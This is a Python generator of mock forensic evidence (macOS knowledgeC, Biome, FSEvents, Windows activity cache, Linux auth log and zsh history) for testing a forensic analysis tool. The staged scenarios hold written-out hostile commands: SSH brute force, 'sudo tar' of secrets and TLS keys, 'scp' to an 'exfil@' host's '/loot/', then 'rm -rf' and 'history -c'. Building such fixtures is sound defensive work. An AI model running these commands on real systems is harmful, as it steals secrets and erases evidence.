"""Generate realistic mock forensic evidence artifacts for macOS, Windows, and Linux."""

from __future__ import annotations

import gzip
import json
import sqlite3
import struct
import sys
import zlib
from datetime import datetime, timedelta, timezone
from pathlib import Path

_PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(_PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(_PROJECT_ROOT))

from core.security import COREDATA_EPOCH_OFFSET

TZ_TAIPEI = timezone(timedelta(hours=8))


def _to_coredata(dt: datetime) -> float:
    return dt.astimezone(timezone.utc).timestamp() - COREDATA_EPOCH_OFFSET


def _to_unix(dt: datetime) -> int:
    return int(dt.astimezone(timezone.utc).timestamp())


def _create_mock_macos_db(db_path: Path) -> Path:
    if db_path.exists():
        db_path.unlink()

    conn = sqlite3.connect(db_path)
    try:
        conn.executescript(
            """
            CREATE TABLE ZSTRUCTUREDMETADATA (
                Z_PK INTEGER PRIMARY KEY AUTOINCREMENT,
                Z_DKSAFARIHISTORYMETADATAKEY__URL TEXT,
                Z_DKSAFARIHISTORYMETADATAKEY__TITLE TEXT,
                Z_DKAPPLICATIONACTIVITYMETADATAKEY__USERACTIVITYREQUIREDSTRING TEXT
            );

            CREATE TABLE ZOBJECT (
                Z_PK INTEGER PRIMARY KEY AUTOINCREMENT,
                ZSTREAMNAME TEXT NOT NULL,
                ZVALUESTRING TEXT,
                ZVALUEINTEGER INTEGER,
                ZSTARTDATE REAL NOT NULL,
                ZENDDATE REAL,
                ZCREATIONDATE REAL NOT NULL,
                ZSTRUCTUREDMETADATA INTEGER
            );
            """
        )

        def add_record(
            stream: str,
            start_dt: datetime,
            duration_sec: int,
            val_str: str | None = None,
            val_int: int | None = None,
            url: str | None = None,
            title: str | None = None,
            activity_detail: str | None = None,
        ) -> None:
            meta_pk = None
            if url or title or activity_detail:
                cur = conn.execute(
                    """
                    INSERT INTO ZSTRUCTUREDMETADATA (
                        Z_DKSAFARIHISTORYMETADATAKEY__URL,
                        Z_DKSAFARIHISTORYMETADATAKEY__TITLE,
                        Z_DKAPPLICATIONACTIVITYMETADATAKEY__USERACTIVITYREQUIREDSTRING
                    ) VALUES (?, ?, ?)
                    """,
                    (url, title, activity_detail),
                )
                meta_pk = cur.lastrowid

            cd_start = _to_coredata(start_dt)
            cd_end = _to_coredata(start_dt + timedelta(seconds=duration_sec))
            conn.execute(
                """
                INSERT INTO ZOBJECT (
                    ZSTREAMNAME, ZVALUESTRING, ZVALUEINTEGER,
                    ZSTARTDATE, ZENDDATE, ZCREATIONDATE, ZSTRUCTUREDMETADATA
                ) VALUES (?, ?, ?, ?, ?, ?, ?)
                """,
                (stream, val_str, val_int, cd_start, cd_end, cd_start, meta_pk),
            )

        # Normal daytime activity (2026-12-14 09:00 - 18:00 UTC+8)
        day_base = datetime(2026, 12, 14, 9, 0, 0, tzinfo=TZ_TAIPEI)
        add_record("/display/isBacklit", day_base, 1, val_int=1)
        add_record("/device/isLocked", day_base + timedelta(seconds=5), 1, val_int=0)
        add_record(
            "/app/usage",
            day_base + timedelta(minutes=2),
            5400,
            val_str="com.microsoft.VSCode",
            activity_detail="/Users/alice.lin/Projects/forensic-mind/core/models.py",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=1, minutes=35),
            1800,
            val_str="com.tinyspeck.slackmacgap",
        )
        add_record(
            "/app/intents",
            day_base + timedelta(hours=2, minutes=15),
            600,
            val_str="com.apple.Safari",
            url="https://intranet.corp.local/docs/Q4_Report?token=eyJhbGciOiJIUzI1NiJ9",
            title="Q4 Internal Engineering Roadmap",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=5),
            7200,
            val_str="com.google.Chrome",
        )
        add_record(
            "/app/usage",
            day_base + timedelta(hours=7, minutes=10),
            2400,
            val_str="com.microsoft.VSCode",
        )
        add_record("/device/isLocked", day_base + timedelta(hours=9, minutes=5), 1, val_int=1)
        add_record("/display/isBacklit", day_base + timedelta(hours=9, minutes=6), 1, val_int=0)

        # Suspicious off-hours exfiltration sequence (2026-12-15 01:45 - 02:10 UTC+8)
        night = datetime(2026, 12, 15, 1, 45, 0, tzinfo=TZ_TAIPEI)
        add_record("/display/isBacklit", night, 1, val_int=1)
        add_record("/device/isLocked", night + timedelta(seconds=12), 1, val_int=0)
        add_record(
            "/app/usage",
            night + timedelta(seconds=40),
            420,
            val_str="com.apple.Terminal",
            activity_detail="zsh - /Users/alice.lin/Documents/Secrets",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=8),
            120,
            val_str="com.apple.finder",
            activity_detail="/Users/alice.lin/Documents/Q4_Financials.zip",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=10, seconds=20),
            300,
            val_str="com.apple.Terminal",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=15, seconds=35),
            180,
            val_str="ru.keepcoder.Telegram",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=19),
            90,
            val_str="com.apple.Terminal",
        )
        add_record(
            "/app/usage",
            night + timedelta(minutes=20, seconds=45),
            150,
            val_str="ru.keepcoder.Telegram",
        )
        add_record("/device/isLocked", night + timedelta(minutes=24), 1, val_int=1)
        add_record("/display/isBacklit", night + timedelta(minutes=24, seconds=10), 1, val_int=0)

        conn.commit()
    finally:
        conn.close()

    return db_path


def _create_mock_windows_db(db_path: Path) -> Path:
    if db_path.exists():
        db_path.unlink()

    conn = sqlite3.connect(db_path)
    try:
        conn.executescript(
            """
            CREATE TABLE Activity (
                Id TEXT PRIMARY KEY,
                AppId TEXT NOT NULL,
                ActivityType INTEGER NOT NULL,
                StartTime INTEGER NOT NULL,
                EndTime INTEGER,
                LastModifiedTime INTEGER NOT NULL,
                Payload TEXT,
                ClipboardPayload TEXT
            );
            """
        )

        def add_activity(
            act_id: str,
            exe_path: str,
            start_dt: datetime,
            duration_sec: int,
            payload: dict | None = None,
            clipboard: dict | None = None,
            activity_type: int = 5,
        ) -> None:
            app_id_json = json.dumps(
                [
                    {"application": exe_path, "platform": "windows_win32"},
                    {"application": exe_path, "platform": "x_exe_path"},
                ]
            )
            start_unix = _to_unix(start_dt)
            end_unix = start_unix + duration_sec
            conn.execute(
                """
                INSERT INTO Activity (
                    Id, AppId, ActivityType, StartTime, EndTime,
                    LastModifiedTime, Payload, ClipboardPayload
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    act_id,
                    app_id_json,
                    activity_type,
                    start_unix,
                    end_unix,
                    end_unix,
                    json.dumps(payload) if payload else None,
                    json.dumps(clipboard) if clipboard else None,
                ),
            )

        day_base = datetime(2026, 12, 14, 9, 15, 0, tzinfo=TZ_TAIPEI)
        add_activity(
            "win-day-1",
            r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
            day_base,
            3600,
            {"displayText": "Q4_Architecture_Spec.docx", "file": r"C:\Users\bob.chen\Documents\Q4_Architecture_Spec.docx"},
        )
        add_activity(
            "win-day-2",
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            day_base + timedelta(hours=1, minutes=30),
            2400,
            {"displayText": "Corporate Portal", "contentUri": "https://portal.corp.local/dashboard?session=abc987"},
        )
        add_activity(
            "win-day-3",
            r"C:\Users\bob.chen\AppData\Local\Microsoft\Teams\current\Teams.exe",
            day_base + timedelta(hours=4),
            1800,
            {"displayText": "Daily Standup"},
        )
        add_activity(
            "win-day-4",
            r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
            day_base + timedelta(hours=6),
            3000,
            {"displayText": "Budget_2026.xlsx"},
        )

        # Suspicious off-hours Windows sequence (2026-12-15 01:48 - 02:08 UTC+8)
        night = datetime(2026, 12, 15, 1, 48, 0, tzinfo=TZ_TAIPEI)
        add_activity(
            "win-night-1",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            night,
            360,
            {
                "displayText": "Windows PowerShell",
                "file": r"C:\Users\bob.chen\Desktop\stage_secrets.ps1",
                "command_args": r"Compress-Archive -Path C:\Users\bob.chen\Documents\R&D_Keys -DestinationPath C:\Users\bob.chen\AppData\Local\Temp\rd_keys.zip",
            },
        )
        add_activity(
            "win-night-2",
            r"C:\Program Files\7-Zip\7zFM.exe",
            night + timedelta(minutes=6, seconds=30),
            240,
            {
                "displayText": "7-Zip File Manager",
                "file": r"C:\Users\bob.chen\AppData\Local\Temp\rd_keys.7z",
            },
        )
        add_activity(
            "win-night-3",
            r"C:\Users\bob.chen\AppData\Roaming\Telegram Desktop\Telegram.exe",
            night + timedelta(minutes=12),
            300,
            {
                "displayText": "Telegram Desktop",
                "description": "Uploaded rd_keys.7z",
            },
            clipboard={"clipboardText": r"C:\Users\bob.chen\AppData\Local\Temp\rd_keys.7z"},
        )

        conn.commit()
    finally:
        conn.close()

    return db_path


def _create_mock_linux_logs(auth_log_path: Path, zsh_history_path: Path) -> tuple[Path, Path]:
    auth_lines = [
        # Normal daytime logins & sudo
        "2026-12-14T09:10:05+08:00 prod-db-01 sshd[2101]: Accepted publickey for devops from 10.0.1.25 port 54120 ssh2",
        "2026-12-14T09:15:30+08:00 prod-db-01 sudo: devops : TTY=pts/0 ; PWD=/home/devops ; USER=root ; COMMAND=/usr/bin/systemctl status postgresql",
        "2026-12-14T14:20:11+08:00 prod-db-01 sudo: devops : TTY=pts/0 ; PWD=/home/devops/app ; USER=root ; COMMAND=/usr/bin/apt-get update",
        # Nighttime brute force -> compromise -> privilege escalation
        "2026-12-15T01:42:10+08:00 prod-db-01 sshd[8811]: Failed password for root from 185.220.101.42 port 49110 ssh2",
        "2026-12-15T01:42:18+08:00 prod-db-01 sshd[8812]: Failed password for root from 185.220.101.42 port 49114 ssh2",
        "2026-12-15T01:42:27+08:00 prod-db-01 sshd[8813]: Failed password for invalid user admin from 185.220.101.42 port 49120 ssh2",
        "2026-12-15T01:42:39+08:00 prod-db-01 sshd[8814]: Failed password for deploy from 185.220.101.42 port 49128 ssh2",
        "2026-12-15T01:42:52+08:00 prod-db-01 sshd[8815]: Failed password for deploy from 185.220.101.42 port 49135 ssh2",
        "2026-12-15T01:43:40+08:00 prod-db-01 sshd[8820]: Accepted password for deploy from 185.220.101.42 port 51922 ssh2",
        "2026-12-15T01:46:15+08:00 prod-db-01 sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/tar -czf /tmp/.cache_backup.tar.gz /home/deploy/company_secrets /etc/nginx/ssl",
        "2026-12-15T01:48:20+08:00 prod-db-01 sudo: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/scp /tmp/.cache_backup.tar.gz exfil@185.220.101.42:/loot/",
    ]
    auth_log_path.write_text("\n".join(auth_lines) + "\n", encoding="utf-8")

    def zsh_line(dt: datetime, elapsed: int, cmd: str) -> str:
        return f": {_to_unix(dt)}:{elapsed};{cmd}"

    day_base = datetime(2026, 12, 14, 9, 12, 0, tzinfo=TZ_TAIPEI)
    night = datetime(2026, 12, 15, 1, 44, 0, tzinfo=TZ_TAIPEI)

    zsh_lines = [
        zsh_line(day_base, 1, "ls -la /home/devops/app"),
        zsh_line(day_base + timedelta(minutes=20), 3, "git status"),
        zsh_line(day_base + timedelta(hours=2), 12, "uv run pytest"),
        zsh_line(night, 1, "whoami && id"),
        zsh_line(night + timedelta(minutes=1), 2, "ls -la /home/deploy/company_secrets"),
        zsh_line(
            night + timedelta(minutes=2, seconds=15),
            18,
            "sudo tar -czf /tmp/.cache_backup.tar.gz /home/deploy/company_secrets /etc/nginx/ssl",
        ),
        zsh_line(
            night + timedelta(minutes=4, seconds=20),
            35,
            "sudo scp /tmp/.cache_backup.tar.gz exfil@185.220.101.42:/loot/",
        ),
        zsh_line(night + timedelta(minutes=6), 1, "rm -rf /tmp/.cache_backup.tar.gz"),
        zsh_line(night + timedelta(minutes=6, seconds=15), 0, "history -c"),
    ]
    zsh_history_path.write_text("\n".join(zsh_lines) + "\n", encoding="utf-8")
    return auth_log_path, zsh_history_path


def _pb_varint(value: int) -> bytes:
    """Encode an unsigned integer as a protobuf base-128 varint."""
    out = bytearray()
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def _pb_len_field(field_number: int, payload: bytes) -> bytes:
    return _pb_varint((field_number << 3) | 2) + _pb_varint(len(payload)) + payload


def _pb_double_field(field_number: int, value: float) -> bytes:
    return _pb_varint((field_number << 3) | 1) + struct.pack("<d", value)


def _pb_varint_field(field_number: int, value: int) -> bytes:
    return _pb_varint(field_number << 3) + _pb_varint(value)


def build_mock_biome_payload(
    stream: str,
    start_dt: datetime,
    end_dt: datetime,
    *,
    bundle_id: str = "com.tinyspeck.chatlyio",
    title: str = "Slack",
    url: str | None = None,
    written_dt: datetime | None = None,
) -> bytes:
    """Build a representative Apple Biome protobuf payload for tests."""
    start_cocoa = _to_coredata(start_dt)
    end_cocoa = _to_coredata(end_dt)
    written_cocoa = _to_coredata(written_dt or end_dt)
    nested_app = _pb_len_field(3, bundle_id.encode("utf-8"))
    metadata_title = _pb_len_field(2, _pb_len_field(3, title.encode("utf-8")))
    metadata_title += _pb_varint_field(3, 2000)
    parts = [
        _pb_len_field(1, stream.encode("utf-8")),
        _pb_double_field(2, start_cocoa),
        _pb_double_field(3, end_cocoa),
        _pb_len_field(4, nested_app),
        _pb_len_field(5, b"FFE90A50-368B-42A5-B888-AA6ECC6668B3"),
        _pb_len_field(7, metadata_title),
        _pb_double_field(8, written_cocoa),
        _pb_varint_field(10, (1 << 64) - 18000),
    ]
    if url:
        parts.append(_pb_len_field(9, url.encode("utf-8")))
    return b"".join(parts)


def build_mock_segb_v1(
    records: list[tuple[int, bytes, float, float]],
) -> bytes:
    """Build a minimal SEGB v1 container.

    Args:
        records: List of ``(state, payload, cocoa_ts1, cocoa_ts2)`` tuples.
    """
    body = bytearray()
    end_of_data = 56
    for state, payload, ts1, ts2 in records:
        crc = zlib.crc32(payload) & 0xFFFFFFFF
        body.extend(struct.pack("<iiddIi", len(payload), state, ts1, ts2, crc, 0))
        body.extend(payload)
        end_of_data = 56 + len(body)
        padding = (-len(body)) % 8
        body.extend(b"\x00" * padding)
    header = bytearray(56)
    struct.pack_into("<I", header, 0, end_of_data)
    header[52:56] = b"SEGB"
    return bytes(header) + bytes(body)


def build_mock_segb_v2(
    records: list[tuple[int, bytes, float]],
    *,
    creation_ts: float,
    file_size: int = 1024,
) -> bytes:
    """Build a minimal SEGB v2 container with trailer entries.

    Args:
        records: List of ``(state, payload, cocoa_creation_ts)`` tuples.
        creation_ts: Cocoa timestamp stored in the 32-byte file header.
        file_size: Total container size (padded with zeros before the trailer).
    """
    body = bytearray()
    trailer_entries: list[tuple[int, int, float]] = []
    for state, payload, ts in records:
        crc = zlib.crc32(payload) & 0xFFFFFFFF
        body.extend(struct.pack("<Ii", crc, 0))
        body.extend(payload)
        trailer_entries.append((len(body), state, ts))
        body.extend(b"\x00" * ((-len(body)) % 4))

    header = struct.pack("<4sid16s", b"SEGB", len(records), creation_ts, b"\x00" * 16)
    trailer = b"".join(
        struct.pack("<iid", end_offset, state, ts)
        for end_offset, state, ts in trailer_entries
    )
    minimum_size = len(header) + len(body) + len(trailer) + 16
    total_size = max(file_size, minimum_size)
    padding = total_size - len(header) - len(body) - len(trailer)
    return header + bytes(body) + (b"\x00" * padding) + trailer


def build_mock_fsevents_page(
    records: list[dict],
    version: int = 2,
) -> bytes:
    """Build one DLS page (``1SLD``/``2SLD``/``3SLD``) for tests."""
    if version not in (1, 2, 3):
        raise ValueError("version must be 1, 2, or 3")
    body = bytearray()
    for record in records:
        path_bytes = str(record["path"]).encode("utf-8") + b"\x00"
        event_id = int(record["event_id"])
        flags = int(record["flags"])
        if version == 1:
            tail = struct.pack("<QI", event_id, flags)
        elif version == 2:
            tail = struct.pack("<QIq", event_id, flags, int(record.get("node_id", 0)))
        else:
            tail = struct.pack(
                "<QIqi",
                event_id,
                flags,
                int(record.get("node_id", 0)),
                int(record.get("uid", 0)),
            )
        body.extend(path_bytes)
        body.extend(tail)
    page_size = 12 + len(body)
    header = f"{version}SLD".encode("ascii") + b"\x00" * 4 + struct.pack("<I", page_size)
    return header + bytes(body)


def build_mock_fsevents_log(
    records: list[dict],
    version: int = 2,
    *,
    compress: bool = True,
    mtime: int = 1765750000,
) -> bytes:
    """Build a FSEvents log (GZIP by default) containing one DLS page."""
    page = build_mock_fsevents_page(records, version=version)
    if not compress:
        return page
    return gzip.compress(page, mtime=mtime)


def generate_mock_fsevents_biome(output_dir: Path | None = None) -> dict[str, Path]:
    """Generate mock FSEvents and Biome SEGB artifacts without touching existing mocks.

    Returns:
        Mapping of labels to generated paths (FSEvents directory, Biome root,
        SEGB v1 file, and SEGB v2 file).
    """
    target_dir = Path(output_dir) if output_dir else Path(__file__).resolve().parent
    target_dir.mkdir(parents=True, exist_ok=True)

    fsevents_dir = target_dir / "mock_fseventsd"
    fsevents_dir.mkdir(parents=True, exist_ok=True)
    fsevents_log = fsevents_dir / "0000000000000001"
    fsevents_log.write_bytes(
        build_mock_fsevents_log(
            [
                {
                    "path": "/Users/alice.lin/Documents/Q4_Financials.zip",
                    "event_id": 700001,
                    "flags": 0x00800000 | 0x00000001,
                    "node_id": 123456,
                },
                {
                    "path": "/Users/alice.lin/Library/Application Support/Telegram",
                    "event_id": 700002,
                    "flags": 0x01000000 | 0x00000002,
                    "node_id": 123457,
                },
            ],
            version=2,
            compress=True,
        )
    )
    (fsevents_dir / "fseventsd-uuid").write_text(
        "6F1C2D9A-0000-4000-8000-000000000001", encoding="utf-8"
    )

    biome_root = target_dir / "mock_biome"
    v1_path = (
        biome_root
        / "streams"
        / "restricted"
        / "_DKEvent.App.Install"
        / "local"
        / "725413380000000"
    )
    v1_path.parent.mkdir(parents=True, exist_ok=True)
    start = datetime(2026, 12, 14, 18, 30, 0, tzinfo=timezone.utc)
    end = start + timedelta(seconds=16)
    payload_v1 = build_mock_biome_payload(
        "/app/install",
        start,
        end,
        bundle_id="com.tinyspeck.chatlyio",
        title="Slack",
        written_dt=end,
    )
    v1_bytes = build_mock_segb_v1(
        [
            (1, payload_v1, _to_coredata(start), _to_coredata(end)),
            (3, b"", _to_coredata(end + timedelta(seconds=30)),
             _to_coredata(end + timedelta(seconds=30))),
        ]
    )
    v1_path.write_bytes(v1_bytes)

    v2_path = (
        biome_root
        / "streams"
        / "restricted"
        / "_DKEvent.Safari.History"
        / "local"
        / "725413390000000"
    )
    v2_path.parent.mkdir(parents=True, exist_ok=True)
    safari_start = datetime(2026, 12, 15, 1, 45, 0, tzinfo=timezone.utc)
    safari_end = safari_start + timedelta(seconds=1)
    payload_v2 = build_mock_biome_payload(
        "/safari/history",
        safari_start,
        safari_end,
        bundle_id="com.apple.Safari",
        title="Quarterly Report",
        url="https://intranet.corp.local/Q4",
        written_dt=safari_end,
    )
    v2_bytes = build_mock_segb_v2(
        [
            (1, payload_v2, _to_coredata(safari_start)),
        ],
        creation_ts=_to_coredata(safari_start),
        file_size=1024,
    )
    v2_path.write_bytes(v2_bytes)

    return {
        "macos_fsevents_dir": fsevents_dir,
        "macos_biome_root": biome_root,
        "macos_segb_v1": v1_path,
        "macos_segb_v2": v2_path,
    }


def generate_all_mock_evidence(output_dir: Path | None = None) -> dict[str, Path]:
    """Generate mock macOS, Windows, and Linux forensic evidence artifacts.

    Args:
        output_dir: Directory to write generated files into. Defaults to ``sample_data/``.

    Returns:
        Mapping of artifact label to generated ``pathlib.Path``.
    """
    target_dir = Path(output_dir) if output_dir else Path(__file__).resolve().parent
    target_dir.mkdir(parents=True, exist_ok=True)

    macos_path = _create_mock_macos_db(target_dir / "mock_knowledgeC.db")
    windows_path = _create_mock_windows_db(target_dir / "mock_ActivitiesCache.db")
    auth_path, zsh_path = _create_mock_linux_logs(
        target_dir / "mock_linux_auth.log",
        target_dir / "mock_linux_zsh_history",
    )

    return {
        "macos_knowledgeC": macos_path,
        "windows_activities": windows_path,
        "linux_auth_log": auth_path,
        "linux_zsh_history": zsh_path,
    }


if __name__ == "__main__":
    generated = generate_all_mock_evidence()
    print("Generated mock forensic evidence artifacts:")
    for label, path in generated.items():
        print(f"  - {label}: {path} ({path.stat().st_size} bytes)")
